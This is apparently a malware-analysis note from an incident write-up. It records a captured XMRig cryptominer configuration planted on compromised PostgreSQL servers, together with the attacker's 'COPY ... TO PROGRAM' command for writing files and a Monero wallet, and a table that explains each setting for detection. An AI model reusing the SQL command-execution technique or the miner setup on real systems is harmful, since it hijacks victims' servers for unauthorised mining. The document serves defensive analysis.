# Full XMRig config (capture of 2026-12-08 20:42 UTC)

Written to `/tmp/.x/config.json` with `COPY (SELECT t FROM _wf) TO PROGRAM 'base64 -d > /tmp/.x/config.json'`.
SHA-256 of the decoded file: `95f5df410163b693ce1109bd47bacdf9d0e88b43e171f98eeb33e6f6cc711136` (1174 bytes).

This capture completes the fragment in [03_config_fragment.md](03_config_fragment.md): the initial part is identical, apart from the log path (now `/tmp/.x/xmr.log`).

```json
{
  "autosave": false,
  "background": true,
  "colors": false,
  "log-file": "/tmp/.x/xmr.log",
  "print-time": 15,
  "dns": { "ipv6": false, "ttl": 30 },
  "cpu": { "enabled": true, "huge-pages": true, "max-threads-hint": 100, "priority": 5 },
  "donate-level": 0,
  "http": { "enabled": true, "host": "127.0.0.1", "port": 18001, "restricted": true },
  "pools": [
    { "url": "xmr-ru.kryptex[.]network:7029", "user": "<WALLET>.PG1028PL", "pass": "x", "coin": "monero", "keepalive": true, "tls": false, "enabled": true },
    { "url": "xmr-us-east1.nanopool[.]org:10300", "user": "<WALLET>.PG1028PL", "pass": "x", "coin": "monero", "keepalive": true, "tls": false, "enabled": true },
    { "url": "xmr-hk.kryptex[.]network:7029", "user": "<WALLET>.PG1028PL", "pass": "x", "coin": "monero", "keepalive": true, "tls": false, "enabled": true }
  ],
  "randomx": { "mode": "fast" },
  "retries": 3,
  "retry-pause": 5
}
```

`<WALLET>` (Monero, 95 characters):

```
4Ao7AGamzR4cs4E4uK5tcFF9TR6ouXMY4LAi64jHGYQZRWYCupQ7coBGzE7BtcHBWvQFreNEMg1s9iws7ejgwZtB1gQ55Uq
```

| Key | Effect |
|---|---|
| `donate-level: 0` | Disables the donation to the XMRig developers |
| `http` on `127.0.0.1:18001`, `restricted` | Read-only local API (unusual port: useful for detection) |
| `pools` | Three public pools without TLS: Kryptex (RU, HK) and Nanopool (US-East) |
| `user` `<WALLET>.PG1028PL` | Fixed worker name: all PostgreSQL victims of this variant appear as `PG1028PL` |
| `randomx.mode: fast` | Full RandomX dataset in RAM (about 2 GB) |

Note: the script [07_watch.sh](07_watch.sh) uses `xmr-us-east1.nanopool[.]org:10343` as a fallback pool (a different port from the one in the config) only in the telemetry message, when the log does not yet contain a job.
